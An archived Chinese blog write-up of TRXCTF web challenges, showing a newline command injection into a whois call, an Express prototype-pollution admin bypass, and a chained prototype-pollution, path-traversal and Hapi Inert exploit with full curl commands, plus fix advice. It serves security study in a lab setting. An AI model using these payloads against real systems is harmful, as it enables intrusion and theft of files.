---
title: TRXCTF
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/04/29/trxctf
published_at: '2026-04-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: TRXCTF Who Is He https://ctf.theromanxpl…
license: 版权归原作者所有
content_hash: sha256:34c980f64c2ba1102698ab6bfd996e51b16a3216b73b029b0185346e8632e312
---

> **原文标题**：TRXCTF
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/04/29/trxctf>
> **发布日期**：2026-04-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年4月29日2026年4月29日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

# TRXCTF

## Who Is He

https://ctf.theromanxpl0.it/attachments/21/ca2d660e0491cc8d7ff9f92c2887def6/web_who-is-he.zip

![image-20260425153901070](./images/02.webp)

查询WHOISHE信息，同时给了输入框，想到可以利用SSRF

![image-20260425154016347](./images/03.webp)

后端：

```ruby
require 'sinatra'
require 'open3'

set :bind, '0.0.0.0'
set :port, 4567

get '/' do
  erb :index
end

post '/lookup' do
  @domain = params[:domain]
  if @domain && @domain.match?(/^[a-z.-]+$/)
    stdout, stderr, status = Open3.capture3("whois #{@domain}")
    @result = stdout.empty? ? stderr : stdout
    @success = status.success?
  else
    @error = "Invalid domain format"
  end
  erb :result
end
```

输入的值是domain:

`capture3("whois #{@domain}")`

domain经过正则表达式，之后被解析，正则表达式过滤不强，可以用换行符`%0a`:

`baidu.com%0als`

![image-20260425154627164](./images/04.webp)

![image-20260425154557946](./images/05.webp)

## **Junkiness**

Someone threw the flag in the trash can, will you be able to recover it?

https://ctf.theromanxpl0.it/attachments/20/127e2ed3eefa0a98bd2807c22236abbd/web_junkiness.zip

![image-20260425154821005](./images/06.webp)

```js
const express = require("express");
const session = require("express-session");
const crypto = require("crypto");
const path = require("path");

const FLAG = process.env.FLAG || "TRX{fake_flag}";
const PORT = process.env.PORT || 3000;
const SECRET = crypto.randomBytes(24).toString("hex");

const app = express();

app.use(
    session({
        secret: SECRET,
        resave: false,
        saveUninitialized: true,
        cookie: { secure: false },
    }),
);
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, "public")));

const users = {};

app.post("/register", (req, res) => {
    if (!req.body) {
        return res.status(400).json({ message: "Invalid request." });
    }

    const { username, password } = req.body;

    if (!username || !password) {
        return res.status(400).json({ message: "Username and password required." });
    }

    if (username.length > 8) {
        return res.status(400).json({ message: "Username must not be longer than 8 characters." });
    }

    if (/\W/.test(username)) {
        return res.status(400).json({ message: "Username must be an alphanumeric string." });
    }

    if (Object.keys(users).includes(username)) {
        return res.status(409).json({ message: "User already exists." });
    }

    users[username] = { username, password, isAdmin: false };
    res.status(201).json({ message: "User registered successfully." });
});

app.post("/login", (req, res) => {
    if (!req.body) {
        return res.status(400).json({ message: "Invalid request." });
    }

    const { username, password } = req.body;

    if (!username || !password) {
        return res.status(400).json({ message: "Username and password required." });
    }

    const user = users[username];

    if (!user) {
        return res.status(404).json({ message: "User not found." });
    }

    if (user.password !== password) {
        return res.status(401).json({ message: "Invalid password." });
    }

    req.session.user = user;
    res.json({ message: "Login successful." });
});

app.get("/flag", (req, res) => {
    if (req.session.user && req.session.user.isAdmin) {
        res.json(FLAG);
    } else {
        res.status(403).json({ message: "Forbidden: Admins only." });
    }
});

app.post("/logout", (req, res) => {
    req.session.destroy(() => {
        res.json({ message: "Logged out." });
    });
});

app.listen(PORT, () => {
    console.log(`Server running on http://0.0.0.0:${PORT}`);
});
```

写的很清楚，如果是admin，/flag路由就会给Flag

在app.js里面：

```js
app.use(express.urlencoded({ extended: true }));
```

这一条开启了，可以提交嵌套表单：

```
username[]=__proto__
password[password]=123
password[isAdmin]=true
```

在app.js里没有直接修改isAdmin的逻辑，请看：

```js
const users = {}; #创建了一个空对象
users[username] = { username, password, isAdmin: false }; #给user对象添加一个子对象username,即user.username，这个对象里面有 username, password, isAdmin: false
```

所以，注册发送的data是：username=111&password=888

可以这样修改:

```javascript
username[]=__proto__&password[password]=1&password[isAdmin]=true
```

进入后端就变成：

```javascript
user = {
    username:["__proto__"]
    password: {
        password:"123"
        isAdmin:"true"
    },
isAdmin:"true"
};
```

现在 `users` 的原型上有一个属性：

```
password: {
  password: "123",
  isAdmin: "true"
}
```

所以登录时用：

```
username=password&password=123
```

后端会执行：

```
const user = users["password"];
```

因为 `users` 自己没有 `password` 这个对象，于是会去原型链上找，取到：

```
{
  password: "123",
  isAdmin: "true"
}
```

然后密码判断通过，password这个用户isAdmin状态就是true，即可拿到flag

## **nemui**

```bash
Titeaux请求在我们走高速公路时在休息区停留，但他迷路了！他发给我们这些照片，让我们去接他。

旗帜格式：TRX{XX.XXX_Y.YYY}（纬度和经度截断至小数点后3位，并用下划线分隔，例如TRX{1.234_5.678}）
```

附件地址：

https://ctf.theromanxpl0.it/attachments/29/eca50e24a8c8229beac41d2985a79feb/osint_titto1.jpg

https://ctf.theromanxpl0.it/attachments/29/7cfadfed4b9529ecbcc9a391f26759c4/osint_titto2.jpg

## SHORT-NOTE

这题是一个典型的“组合漏洞”题：单看每个点都不够拿 flag，但把它们串起来之后，能稳定从靶机读出 /secrets/super_secret_flag.txt。关键代码在 server.js (line 11)、server.js (line 30)、server.js (line 54)、server.js (line 81) 和 Dockerfile (line 9)。

**题目功能概述**

应用是一个简单的笔记系统：

1. POST /notes 创建笔记
2. GET /notes 列出笔记
3. GET /note/{title} 按标题读取单个笔记文件

笔记被存到：

```
const STORE = path.join(os.tmpdir(), `notes_${Math.random().toString(36).substring(2, 15)}`);
```

也就是系统临时目录下的随机子目录。

Dockerfile 里又明确告诉了 flag 的位置：

```
RUN mkdir /secrets COPY flag.txt /secrets/super_secret_flag.txt
```

所以最终目标很明确：想办法让服务端返回 /secrets/super_secret_flag.txt。

---

**漏洞点 1：自写 query parser 导致原型污染**

parseQuery() 自己解析查询字符串，支持 a[b]=c 这种嵌套结构：

```js
function parseQuery(qs = '') {
  const out = {};
  for (const pair of qs.split('&')) {
    if (!pair) continue;
    let [k, v = ''] = pair.split('=');
    k = decodeURIComponent(k.replace(/\+/g, ' '));
    v = decodeURIComponent(v.replace(/\+/g, ' '));
    const parts = k.split(/\[|\]/).filter(Boolean);
    let cur = out;
    for (let i = 0; i < parts.length - 1; i++) {
      cur = cur[parts[i]] = cur[parts[i]] || {};
    }
    cur[parts.at(-1)] = v;
  }
  return out;
}
```

问题在于它没有过滤 **proto**、constructor、prototype 这些敏感键。

比如请求：

```
/notes?__proto__[lookupCompressed]=true
```

解析过程会变成：

1. parts = [“**proto**“, “lookupCompressed”]
2. cur 初始是 out
3. cur[“**proto**“] 实际上拿到的是 Object.prototype
4. 然后 cur 被推进到 Object.prototype
5. 最后一行执行：

```
cur["lookupCompressed"] = "true"
```

等价于：

```
Object.prototype.lookupCompressed = "true"
```

这就把所有普通对象都污染了。

同理：

```
/notes?__proto__[lookupMap][gzip]=crets/super_secret_flag.txt
```

会把：

```
Object.prototype.lookupMap = { gzip: "crets/super_secret_flag.txt" }
```

也挂到原型链上。

这就是第一个核心点：**任意原型污染**。

---

**漏洞点 2：title 只限制长度，不限制路径字符**

标题校验函数只有三条规则：

```
const validateTitle = t => {  if (!t) throw new Error('Title required');  if (typeof t !== 'string') throw new Error('Title must be a string');  if (t.length > 8) throw new Error('Title too long (max 8 chars)');  return t; };
```

它完全没有禁止：

- ..
- /
- \

所以 ../../se 这种字符串是合法 title，只要长度不超过 8。

再看文件路径拼接：

```
const file = t => path.join(STORE, t);
```

这意味着 title 会直接参与路径拼接和规范化。

在 Linux 容器里，假设：

```
STORE = /tmp/notes_xxx
```

那么：

```
path.join('/tmp/notes_xxx', '../../se')
```

结果就是：

```
/se
```

也就是说，虽然应用本意是把笔记写进 /tmp/notes_xxx，但我们实际上可以用 ../../se 把文件写到容器根目录 /se。

这就是第二个核心点：**路径穿越导致任意路径读写**。

---

**漏洞点 3：h.file(…, { confine: false }) 关闭了目录限制**

单文件读取接口是：

```
const filepath = file(title); await fs.access(filepath); return h  .file(filepath, { confine: false, filename: title })  .type('application/json');
```

这里的 confine: false 很关键。

Hapi/Inert 本来可以把文件访问限制在某个目录内，但这里主动把限制关掉了。所以只要 filepath 指向的是一个真实存在的路径，Inert 就愿意发出去。

不过这时还有一个问题：虽然已经有路径穿越，**我们还是没法直接读 flag**。因为 flag 路径太长了。

如果直接请求：

```
/note/../../secrets/super_secret_flag.txt
```

会先经过 validateTitle()，而这个 title 长度远大于 8，直接被拦住。

所以题目的关键不是“有没有 LFI”，而是：**如何在 8 个字符的限制下，把一个很长的真实路径间接拼出来**。

---

**漏洞点 4：Inert 的 lookupCompressed 机制可以帮我们补长路径**

Hapi 的 Inert 在发送文件时，有一个“预压缩文件查找”机制。

逻辑大意是：

1. 如果客户端声明支持 gzip
2. 且 lookupCompressed 为真
3. 就去找“原文件路径 + 压缩扩展名”的那个文件

伪代码等价于：

```
if (settings.lookupCompressed) {  const extension = lookupMap[encoding];  const candidate = source.path + extension;  // 如果 candidate 存在，就返回它 }
```

而我们的路由里传给 h.file() 的 options 只有：

```
{ confine: false, filename: title }
```

表面上没有 lookupCompressed 和 lookupMap，但在 JavaScript 里，属性查找会沿着原型链走。

所以一旦前面把：

```
Object.prototype.lookupCompressed = "true" Object.prototype.lookupMap = { gzip: "crets/super_secret_flag.txt" }
```

挂上去，那么这个 options 对象在 Inert 看来，就等价于：

```
{  confine: false,  filename: title,  lookupCompressed: "true",  lookupMap: {    gzip: "crets/super_secret_flag.txt"  } }
```

这就把第三个点和第一个点连起来了。

---

**完整利用思路**

现在把所有点拼起来：

1. 我们不能直接读 /secrets/super_secret_flag.txt，因为 title 最长 8
2. 但我们可以创建一个叫 ../../se 的笔记，对应真实路径 /se
3. 再通过原型污染，把 Inert 的 lookupCompressed 打开
4. 把 lookupMap.gzip 设成 crets/super_secret_flag.txt
5. 然后请求 /note/../../se，让 Inert 尝试读取：

```
/se + crets/super_secret_flag.txt = /secrets/super_secret_flag.txt
```

这就把原本过长的路径拆成了两部分：

- 前 8 个字符由 title 控制：../../se
- 剩余长后缀由原型污染注入给 Inert：crets/super_secret_flag.txt

这就是整题的真正利用链。

---

**利用步骤**

第一步，先创建 /se 这个文件。请求体里 title 用 ../../se，长度刚好是 8：

```
POST /notes Content-Type: application/json {"title":"../../se","content":"x"}
```

服务端会把它写成：

```
/se
```

这里内容是什么无所谓，只要文件存在就行。因为后面 GET /note/{title} 里有一行：

```
await fs.access(filepath);
```

如果 /se 不存在，读取流程会在这里提前失败。

第二步，利用 query parser 做原型污染：

```
GET /notes?__proto__[lookupCompressed]=true&__proto__[lookupMap][gzip]=crets/super_secret_flag.txt
```

这一步做完以后，所有普通对象基本都能从原型链上拿到：

```
lookupCompressed = "true" lookupMap.gzip = "crets/super_secret_flag.txt"
```

第三步，触发 Inert 的预压缩文件查找：

```
GET /note/..%2f..%2fse Accept-Encoding: gzip
```

为什么一定要带 Accept-Encoding: gzip？

因为 Inert 只有在客户端声明支持 gzip 时，才会使用 lookupMap.gzip 那条分支。没有这个请求头，它就只会老老实实返回 /se 本身。

---

**实际利用命令**

最稳的是直接用 curl –raw，因为服务端最终会带一个假的：

```
Content-Encoding: gzip
```

但 flag 文件本身其实不是 gzip 压缩数据。如果你用会自动解压的客户端，反而可能报错。

利用命令如下：

```
curl -X POST 'http://TARGET/notes' \  -H 'Content-Type: application/json' \  --data '{"title":"../../se","content":"x"}' curl -g 'http://TARGET/notes?__proto__[lookupCompressed]=true&__proto__[lookupMap][gzip]=crets/super_secret_flag.txt' curl -g --raw -H 'Accept-Encoding: gzip' \  'http://TARGET/note/..%2f..%2fse'
```

如果第一次创建返回 409，通常也没关系，说明 /se 已经存在了，可以继续打后两步。

---

**为什么最后返回的是 flag，而不是 /se 的内容**

这点很重要。

正常情况下，请求 /note/../../se 会返回 /se 文件内容，也就是我们自己写进去的那份 JSON 笔记。

但是一旦污染了 lookupCompressed，Inert 会优先尝试找“压缩版本”的替代文件，也就是：

```
/se + lookupMap["gzip"]
```

由于我们把 lookupMap[“gzip”] 设成了：

```
crets/super_secret_flag.txt
```

所以候选路径就是：

```
/secrets/super_secret_flag.txt
```

而这个文件真实存在，Dockerfile 已经证明了这一点。于是 Inert 会改用它作为最终响应体。

---

**攻击成功后的一个现象**

实战里污染成功后，经常还能看到响应头里出现奇怪的：

```
Set-Cookie: undefined=; Secure; HttpOnly; SameSite=Strict
```

这不是拿 flag 必需的步骤，但它说明原型污染已经影响到了 Hapi 内部别的对象处理逻辑，算是一个很明显的 side effect。

---

**最终 flag**

我实际对你给的远程靶机打出来的结果是：

```
TRX{https://www.youtube.com/watch?v=OWbtxdq5rvQ}
```

---

**这题的核心总结**

这题的难点不在于“找单个洞”，而在于把三个点组合起来：

1. parseQuery() 可原型污染
2. title 可路径穿越，但长度只有 8
3. Inert 的 lookupCompressed 会做“原路径 + 后缀”的拼接读取

因此最优利用不是直接读 flag，而是：

1. 先用 8 字符 title 落一个短前缀路径 /se
2. 再用原型污染给 Inert 塞一个长后缀
3. 最后借 Inert 的文件查找逻辑自动拼出真实 flag 路径

这条链很短，但思路很干净。

---

**修复建议**

如果从开发角度修这题，至少要做这几件事：

- 不要自己手写支持嵌套结构的 query parser，或者至少显式拦截 **proto**、constructor、prototype
- title 必须做白名单校验，例如只允许 [A-Za-z0-9_-]
- 不要把用户输入直接送进 path.join() 后当真实文件路径使用
- 不要对用户可控路径使用 confine: false
- 传给框架的 options 对象最好做“自有属性”处理，避免原型链污染影响行为

[TRXCTF](https://grrchmy.cn/2026/04/29/trxctf/)
<https://grrchmy.cn/2026/04/29/trxctf/>

作者
:   清屿

发布于
:   2026年4月29日

更新于
:   2026年4月29日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#TRXCTF](https://grrchmy.cn/tag/trxctf/)
